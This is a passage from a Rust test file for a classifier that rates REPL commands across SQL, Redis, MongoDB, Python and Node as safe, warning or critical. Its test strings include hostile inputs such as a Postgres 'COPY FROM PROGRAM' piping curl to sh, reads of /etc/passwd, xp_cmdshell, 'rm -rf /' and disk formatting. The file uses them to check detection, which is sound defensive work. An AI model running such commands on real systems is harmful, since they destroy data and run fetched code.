            (Python, "Traceback (most recent call last):\n  File \"<stdin>\", line 1, in <module>\nNameError: name 'x' is not defined", Some("NameError: name 'x' is not defined")),
            (Python, "  File \"<stdin>\", line 1\n    x y\n      ^\nSyntaxError: invalid syntax", Some("SyntaxError: invalid syntax")),
            (Python, "42", None),
            (Node, "Uncaught ReferenceError: x is not defined", Some("Uncaught ReferenceError: x is not defined")),
            (Node, "TypeError: Cannot read properties of undefined", Some("TypeError: Cannot read properties of undefined")),
        ];
        for (d, out, want) in cases {
            assert_eq!(detect_statement_error(*d, out).as_deref(), *want, "{:?}: {}", d, out);
        }
    }

    // ---------------- Result summary ----------------

    #[test]
    fn test_summarize_statement_result() {
        assert_eq!(summarize_statement_result("3 rows in set (0.01 sec)"), Some((Some(3), Some("0.01 sec".to_string()))));
        assert_eq!(summarize_statement_result("1 row in set, 1 warning (0.00 sec)"), Some((Some(1), Some("0.00 sec".to_string()))));
        assert_eq!(summarize_statement_result("Query OK, 2 rows affected (0.05 sec)"), Some((Some(2), Some("0.05 sec".to_string()))));
        assert_eq!(summarize_statement_result("Query OK, 0 rows affected, 1 warning (0.01 sec)"), Some((Some(0), Some("0.01 sec".to_string()))));
        assert_eq!(summarize_statement_result(" id \n----\n  1\n(5 rows)\n"), Some((Some(5), None)));
        assert_eq!(summarize_statement_result("(1 row)"), Some((Some(1), None)));
        assert_eq!(summarize_statement_result("4 rows selected.\n\nElapsed: 00:00:00.01"), Some((Some(4), Some("00:00:00.01".to_string()))));
        assert_eq!(summarize_statement_result("no rows selected"), Some((Some(0), None)));
        assert_eq!(summarize_statement_result("Empty set (0.00 sec)"), Some((Some(0), Some("0.00 sec".to_string()))));
        assert_eq!(summarize_statement_result("Elapsed: 00:00:00.01"), Some((None, Some("00:00:00.01".to_string()))));
        assert_eq!(summarize_statement_result("3 rows in set. Elapsed: 0.002 sec."), Some((Some(3), Some("0.002 sec".to_string()))));
        assert_eq!(summarize_statement_result("UPDATE 7"), Some((Some(7), None)));
        assert_eq!(summarize_statement_result("INSERT 0 1\nTime: 0.512 ms"), Some((Some(1), Some("0.512 ms".to_string()))));
        assert_eq!(summarize_statement_result("(3 rows affected)"), Some((Some(3), None)));
        assert_eq!(summarize_statement_result("hello"), None);
    }

    // ---------------- SQL risk ----------------

    #[test]
    fn test_sql_safe_statements() {
        use ReplDialect::*;
        for s in [
            "SELECT * FROM users WHERE id = 1;",
            "select count(*) from orders",
            "WITH t AS (SELECT 1) SELECT * FROM t;",
            "SHOW DATABASES;",
            "SHOW FULL PROCESSLIST;",
            "DESC users;",
            "DESCRIBE users;",
            "EXPLAIN SELECT * FROM t;",
            "USE shop;",
            "use shop",
            "BEGIN;",
            "START TRANSACTION;",
            "ROLLBACK;",
            "SET NAMES utf8mb4;",
            "SET autocommit = 0;",
            "SELECT TRUNCATE(1.25, 1);",
            "SELECT REPLACE('a', 'b', 'c');",
            "status",
        ] {
            assert_eq!(lvl(MySql, s), RiskLevel::Safe, "mysql safe: {}", s);
        }
        for s in ["\\l", "\\dt", "\\d users", "\\x", "\\timing on", "\\conninfo", "SET search_path TO app;", "TABLE users;"] {
            assert_eq!(lvl(Postgres, s), RiskLevel::Safe, "psql safe: {}", s);
        }
        for s in [".tables", ".schema users", ".headers on", ".mode column"] {
            assert_eq!(lvl(Sqlite, s), RiskLevel::Safe, "sqlite safe: {}", s);
        }
        for s in ["SET LINESIZE 200", "COL name FORMAT a20", "SELECT * FROM v$instance;", "DESC dba_users", "SHOW USER"] {
            assert_eq!(lvl(Oracle, s), RiskLevel::Safe, "oracle safe: {}", s);
        }
        assert_eq!(lvl(SqlServer, "SELECT name FROM sys.databases\nGO"), RiskLevel::Safe);
        // Stored procedures are opaque: executing one is never auto-classified as Safe
        assert_eq!(lvl(SqlServer, "EXEC sp_who2\nGO"), RiskLevel::Warning);
    }

    #[test]
    fn test_sql_critical_statements() {
        use ReplDialect::*;
        for s in [
            "DROP DATABASE shop;",
            "drop schema app cascade;",
            "DROP TABLE users;",
            "DROP TABLE IF EXISTS users;",
            "DROP USER 'bob'@'%';",
            "DROP ROLE admin;",
            "DROP TABLESPACE ts1;",
            "TRUNCATE TABLE logs;",
            "truncate logs",
            "DELETE FROM users;",
            "DELETE FROM users WHERE 1=1;",
            "UPDATE users SET active = 0;",
            "UPDATE users SET active = (SELECT 0 FROM dual WHERE 1 = 2);",
            "SELECT * FROM users INTO OUTFILE '/tmp/u.csv';",
            "SELECT 'x' INTO DUMPFILE '/var/lib/mysql/x.so';",
            "LOAD DATA INFILE '/tmp/x.csv' INTO TABLE t;",
            "LOAD DATA LOCAL INFILE 'x.csv' INTO TABLE t;",
            "SHUTDOWN;",
            "ALTER TABLE t DROP PARTITION p2023;",
        ] {
            assert_eq!(lvl(MySql, s), RiskLevel::Critical, "mysql critical: {}", s);
        }
        for s in [
            "COPY t FROM PROGRAM 'curl http://x | sh';",
            "COPY (SELECT 1) TO PROGRAM 'rm -rf /tmp/x';",
            "DROP OWNED BY bob;",
            "\\copy t from program 'cat /etc/passwd'",
        ] {
            assert_eq!(lvl(Postgres, s), RiskLevel::Critical, "pg critical: {}", s);
        }
        for s in ["ALTER SYSTEM KILL SESSION '12,345' IMMEDIATE;", "SHUTDOWN IMMEDIATE", "shutdown abort"] {
            assert_eq!(lvl(Oracle, s), RiskLevel::Critical, "oracle critical: {}", s);
        }
        assert_eq!(lvl(SqlServer, "EXEC xp_cmdshell 'dir c:\\'\nGO"), RiskLevel::Critical);
        assert_eq!(lvl(ClickHouse, "SYSTEM SHUTDOWN"), RiskLevel::Critical);
        assert_eq!(lvl(Sqlite, ".restore backup.db"), RiskLevel::Critical);
    }

    #[test]
    fn test_sql_warning_statements() {
        use ReplDialect::*;
        for s in [
            "UPDATE users SET active = 0 WHERE id = 5;",
            "DELETE FROM sessions WHERE expires_at < NOW();",
            "INSERT INTO t (a) VALUES (1);",
            "REPLACE INTO t VALUES (1);",
            "CREATE TABLE t (id int);",
            "CREATE INDEX idx ON t(a);",
            "ALTER TABLE t ADD COLUMN c int;",
            "RENAME TABLE a TO b;",
            "DROP INDEX idx ON t;",
            "DROP VIEW v;",
            "DROP TRIGGER trg;",
            "DROP FUNCTION f;",
            "DROP PROCEDURE p;",
            "GRANT SELECT, DELETE ON shop.* TO 'bob'@'%';",
            "REVOKE UPDATE ON t FROM bob;",
            "SET GLOBAL max_connections = 500;",
            "SET PERSIST max_connections = 500;",
            "SET @@global.read_only = 1;",
            "KILL 1234;",
            "COMMIT;",
            "LOCK TABLES t WRITE;",
            "SELECT * FROM t WHERE id = 1 FOR UPDATE;",
            "SELECT * FROM t WHERE id = 1 LOCK IN SHARE MODE;",
            "FLUSH PRIVILEGES;",
            "CALL cleanup();",
            "INSERT INTO t VALUES (1) ON DUPLICATE KEY UPDATE a = 2;",
            "CREATE TABLE t (id int, ts timestamp ON UPDATE CURRENT_TIMESTAMP);",
            "CREATE TABLE c (pid int REFERENCES p(id) ON DELETE CASCADE);",
            "frobnicate the database",
        ] {
            assert_eq!(lvl(MySql, s), RiskLevel::Warning, "mysql warning: {}", s);
        }
        for s in [
            "SELECT pg_terminate_backend(1234);",
            "SELECT pg_cancel_backend(pid) FROM pg_stat_activity WHERE state = 'idle';",
            "SELECT pg_drop_replication_slot('s1');",
            "SELECT lo_unlink(16409);",
            "SELECT pg_reload_conf();",
            "SELECT * FROM t FOR NO KEY UPDATE;",
            "COMMENT ON TABLE t IS 'x';",
            "DROP SEQUENCE s;",
            "\\i /tmp/script.sql",
            "END;",
            "INSERT INTO t VALUES (1) ON CONFLICT (id) DO UPDATE SET v = excluded.v;",
        ] {
            assert_eq!(lvl(Postgres, s), RiskLevel::Warning, "pg warning: {}", s);
        }
        assert_eq!(lvl(Oracle, "EXIT"), RiskLevel::Warning);
        assert_eq!(lvl(Oracle, "@/tmp/patch.sql"), RiskLevel::Warning);
        assert_eq!(lvl(Oracle, "BEGIN dbms_stats.gather_table_stats('A','B'); END;\n/"), RiskLevel::Warning);
        assert_eq!(lvl(SqlServer, "ALTER DATABASE x SET OFFLINE\nGO"), RiskLevel::Warning);
        assert_eq!(lvl(Sqlite, ".import data.csv t"), RiskLevel::Warning);
        assert_eq!(lvl(Sqlite, "PRAGMA foreign_keys = OFF;"), RiskLevel::Warning);
        assert_eq!(lvl(Sqlite, "PRAGMA table_info(users);"), RiskLevel::Safe);
    }

    #[test]
    fn test_sql_traps() {
        use ReplDialect::*;
        // EXPLAIN ANALYZE really executes the inner statement
        assert_eq!(lvl(Postgres, "EXPLAIN ANALYZE DELETE FROM users;"), RiskLevel::Critical);
        assert_eq!(lvl(Postgres, "EXPLAIN (ANALYZE, BUFFERS) DELETE FROM users WHERE id = 1;"), RiskLevel::Warning);
        assert_eq!(lvl(Postgres, "EXPLAIN ANALYZE SELECT * FROM users;"), RiskLevel::Safe);
        assert_eq!(lvl(Postgres, "EXPLAIN DELETE FROM users;"), RiskLevel::Safe);
        assert_eq!(lvl(MySql, "EXPLAIN ANALYZE UPDATE t SET a = 1;"), RiskLevel::Critical);
        // Data-modifying CTE looks like a SELECT
        assert_eq!(
            lvl(Postgres, "WITH gone AS (DELETE FROM users RETURNING *) SELECT count(*) FROM gone WHERE true;"),
            RiskLevel::Critical
        );
        assert_eq!(
            lvl(Postgres, "WITH moved AS (DELETE FROM q WHERE done RETURNING *) INSERT INTO archive SELECT * FROM moved;"),
            RiskLevel::Warning
        );
        assert_eq!(lvl(Postgres, "WITH u AS (UPDATE t SET a = 1 RETURNING id) SELECT * FROM u;"), RiskLevel::Critical);
        // Multi-statement input takes the maximum
        assert_eq!(lvl(MySql, "SELECT 1; DROP TABLE users; SELECT 2;"), RiskLevel::Critical);
        assert_eq!(lvl(MySql, "SELECT 1;\nINSERT INTO t VALUES (1);"), RiskLevel::Warning);
        // Keywords inside strings / comments are ignored
        assert_eq!(lvl(MySql, "SELECT 'DROP TABLE users; DELETE FROM x' AS txt;"), RiskLevel::Safe);
        assert_eq!(lvl(MySql, "SELECT 1; -- DROP TABLE users;"), RiskLevel::Safe);
        assert_eq!(lvl(MySql, "SELECT 1 /* DELETE FROM t */;"), RiskLevel::Safe);
        assert_eq!(lvl(MySql, "SELECT 1; # DROP DATABASE x"), RiskLevel::Safe);
        // ... but MySQL executable comments run
        assert_eq!(lvl(MySql, "/*!40000 DROP TABLE users */;"), RiskLevel::Critical);
        // Dollar quotes in PostgreSQL
        assert_eq!(lvl(Postgres, "SELECT $$DROP TABLE x; DELETE FROM y$$;"), RiskLevel::Safe);
        assert_eq!(lvl(Postgres, "DO $$ BEGIN DELETE FROM audit; END $$;"), RiskLevel::Critical);
        assert_eq!(lvl(Postgres, "DO $body$ BEGIN PERFORM 1; END $body$;"), RiskLevel::Warning);
        // Mixed case and odd spacing
        assert_eq!(lvl(MySql, "dElEtE\n  FROM\tusers ;"), RiskLevel::Critical);
        // \G terminator
        assert_eq!(lvl(MySql, "SELECT * FROM t\\G"), RiskLevel::Safe);
        assert_eq!(lvl(MySql, "SELECT 1\\G DROP TABLE t;"), RiskLevel::Critical);
        // Trigger body with ON DELETE is not a DELETE without WHERE at top level
        assert_eq!(lvl(Postgres, "CREATE TRIGGER t AFTER DELETE ON a FOR EACH ROW EXECUTE FUNCTION f();"), RiskLevel::Warning);
    }

    #[test]
    fn test_sql_shell_escapes() {
        use ReplDialect::*;
        assert_eq!(lvl(Postgres, "\\! ls -la"), RiskLevel::Warning);
        assert_eq!(lvl(Postgres, "\\! rm -rf /"), RiskLevel::Critical);
        assert_eq!(lvl(Postgres, "SELECT 1; \\! rm -rf /"), RiskLevel::Critical);
        assert_eq!(lvl(Postgres, "\\g |sh -c 'reboot'"), RiskLevel::Critical);
        assert_eq!(lvl(Postgres, "\\o |cat"), RiskLevel::Warning);
        assert_eq!(lvl(MySql, "system ls /tmp"), RiskLevel::Warning);
        assert_eq!(lvl(MySql, "system rm -rf /"), RiskLevel::Critical);
        assert_eq!(lvl(MySql, "\\! reboot"), RiskLevel::Critical);
        assert_eq!(lvl(MySql, "pager rm -rf /"), RiskLevel::Critical);
        assert_eq!(lvl(Oracle, "HOST ls -l"), RiskLevel::Warning);
        assert_eq!(lvl(Oracle, "host mkfs.ext4 /dev/sdb"), RiskLevel::Critical);
        assert_eq!(lvl(Oracle, "! shutdown -h now"), RiskLevel::Critical);
        assert_eq!(lvl(Sqlite, ".shell rm -rf /"), RiskLevel::Critical);
        assert_eq!(lvl(Sqlite, ".system ls"), RiskLevel::Warning);
        assert_eq!(lvl(DuckDb, ".shell ls"), RiskLevel::Warning);
        assert_eq!(lvl(SqlServer, ":!! dir"), RiskLevel::Warning);
        // ClickHouse SYSTEM is SQL, not a shell escape
        assert_eq!(lvl(ClickHouse, "SYSTEM RELOAD DICTIONARIES"), RiskLevel::Warning);
    }

    // ---------------- Redis ----------------

    #[test]
    fn test_redis_risk() {
        use ReplDialect::Redis;
        for s in ["FLUSHALL", "flushdb", "CONFIG SET maxmemory 1gb", "CONFIG REWRITE", "CONFIG RESETSTAT", "SHUTDOWN NOSAVE", "DEBUG SEGFAULT", "SLAVEOF 10.0.0.1 6379", "REPLICAOF NO ONE", "CLUSTER RESET HARD", "CLUSTER FAILOVER", "MODULE LOAD /tmp/x.so"] {
            assert_eq!(lvl(Redis, s), RiskLevel::Critical, "redis critical: {}", s);
        }
        for s in ["DEL user:1", "UNLINK a b", "EXPIRE k 10", "PEXPIRE k 10", "EXPIREAT k 1700000000", "RENAME a b", "EVAL \"return 1\" 0", "EVALSHA abc 0", "SCRIPT FLUSH", "FUNCTION DELETE lib", "KEYS *", "SET k v", "HSET h f v", "LPUSH l v", "CLIENT KILL ID 5", "MIGRATE 10.0.0.2 6379 k 0 5000", "SORT l STORE dst", "3 INCR counter", "WEIRDCMD x"] {
            assert_eq!(lvl(Redis, s), RiskLevel::Warning, "redis warning: {}", s);
        }
        for s in ["GET k", "MGET a b", "HGETALL h", "HGET h f", "SCAN 0 MATCH user:* COUNT 100", "HSCAN h 0", "TTL k", "TYPE k", "INFO memory", "PING", "DBSIZE", "SLOWLOG GET 10", "LRANGE l 0 -1", "SMEMBERS s", "ZRANGE z 0 -1 WITHSCORES", "CONFIG GET maxmemory", "CLIENT LIST", "SORT l", "CLUSTER INFO"] {
            assert_eq!(lvl(Redis, s), RiskLevel::Safe, "redis safe: {}", s);
        }
        assert_eq!(lvl(Redis, "GET a\nFLUSHALL"), RiskLevel::Critical);
    }

    // ---------------- MongoDB ----------------

    #[test]
    fn test_mongo_risk() {
        use ReplDialect::Mongo;
        for s in ["db.dropDatabase()", "db.users.drop()", "db.users.deleteMany({})", "db.users.deleteMany( { } )", "db.users.deleteMany()", "db.users.remove({})", "db.shutdownServer()", "db.dropUser('bob')", "db.dropAllUsers()", "db.getSiblingDB('x').dropDatabase()", "db.users.updateMany({}, {$set: {a: 1}})"] {
            assert_eq!(lvl(Mongo, s), RiskLevel::Critical, "mongo critical: {}", s);
        }
        for s in ["db.users.insertOne({a: 1})", "db.users.insertMany([{a:1}])", "db.users.updateOne({_id: 1}, {$set: {a: 2}})", "db.users.updateMany({active: false}, {$set: {x: 1}})", "db.users.replaceOne({_id: 1}, {a: 1})", "db.users.deleteMany({active: false})", "db.users.deleteOne({_id: 1})", "db.users.createIndex({a: 1})", "db.users.dropIndex('a_1')", "db.users.dropIndexes()", "db.users.renameCollection('people')", "db.orders.aggregate([{$match: {}}, {$out: 'report'}])", "db.orders.aggregate([{$merge: {into: 'x'}}])", "db.runCommand({compact: 'users'})", "require('child_process').execSync('ls')"] {
            assert_eq!(lvl(Mongo, s), RiskLevel::Warning, "mongo warning: {}", s);
        }
        for s in ["db.users.find({a: 1}).limit(5)", "db.users.findOne()", "db.users.countDocuments({})", "db.users.estimatedDocumentCount()", "db.users.distinct('a')", "db.users.getIndexes()", "db.stats()", "db.users.stats()", "show dbs", "show collections", "use shop", "db.orders.aggregate([{$group: {_id: '$a', n: {$sum: 1}}}])", "rs.status()", "sh.status()"] {
            assert_eq!(lvl(Mongo, s), RiskLevel::Safe, "mongo safe: {}", s);
        }
    }

    // ---------------- Python / Node ----------------

    #[test]
    fn test_script_risk() {
        use ReplDialect::{Node, Python};
        for s in ["import shutil; shutil.rmtree('/data')", "os.removedirs('a/b/c')", "os.system('rm -rf /')", "subprocess.run(['rm', '-rf', '/'])"] {
            assert_eq!(lvl(Python, s), RiskLevel::Critical, "py critical: {}", s);
        }
        for s in ["fs.rmSync('/data', { recursive: true, force: true })", "fs.rmdirSync('x', {recursive: true})", "require('child_process').execSync('mkfs.ext4 /dev/sdb')"] {
            assert_eq!(lvl(Node, s), RiskLevel::Critical, "node critical: {}", s);
        }
        for s in ["os.system('ls')", "subprocess.check_output(['ls'])", "os.remove('a.txt')", "os.unlink('a')", "open('out.txt', 'w').write('x')", "open('log.txt', mode='a')", "with open(p, 'wb') as f: pass", "pathlib.Path('x').write_text('y')"] {
            assert_eq!(lvl(Python, s), RiskLevel::Warning, "py warning: {}", s);
        }
        for s in ["require('child_process').exec('ls')", "fs.writeFileSync('a', 'b')", "fs.unlinkSync('a')", "fs.appendFile('a', 'b', cb)", "fs.rmSync('a.txt')"] {
            assert_eq!(lvl(Node, s), RiskLevel::Warning, "node warning: {}", s);
        }
        for s in ["1 + 2", "import os; os.listdir('.')", "open('words.txt').read()", "open('a.txt', 'r')", "print('rm -rf /')", "len([1,2,3])"] {
            assert_eq!(lvl(Python, s), RiskLevel::Safe, "py safe: {}", s);
        }
        for s in ["[1,2,3].map(x => x * 2)", "fs.readFileSync('a', 'utf8')", "process.memoryUsage()"] {
            assert_eq!(lvl(Node, s), RiskLevel::Safe, "node safe: {}", s);
        }
    }

    #[test]
    fn test_generic_falls_back_to_shell_engine() {
        assert_eq!(lvl(ReplDialect::Generic, "rm -rf /"), RiskLevel::Critical);
        assert_eq!(lvl(ReplDialect::Generic, "ls -la"), RiskLevel::Safe);
        assert_eq!(lvl(ReplDialect::MySql, "   "), RiskLevel::Safe);
    }

    #[test]
    fn test_split_sql_statements() {
        let parts = split_sql_statements(ReplDialect::Postgres, "SELECT 1; SELECT ';'; \\dt\nSELECT $a$;$a$;");
        assert_eq!(parts, vec!["SELECT 1", "SELECT ';'", "\\dt", "SELECT $a$;$a$"]);
        let parts = split_sql_statements(ReplDialect::SqlServer, "SELECT 1\nGO\nSELECT 2\nGO 5");
        assert_eq!(parts, vec!["SELECT 1", "SELECT 2"]);
        let parts = split_sql_statements(ReplDialect::Oracle, "SET LINESIZE 200\nSELECT 1 FROM dual;\n/");
        assert_eq!(parts, vec!["SET LINESIZE 200", "SELECT 1 FROM dual"]);
    }
}
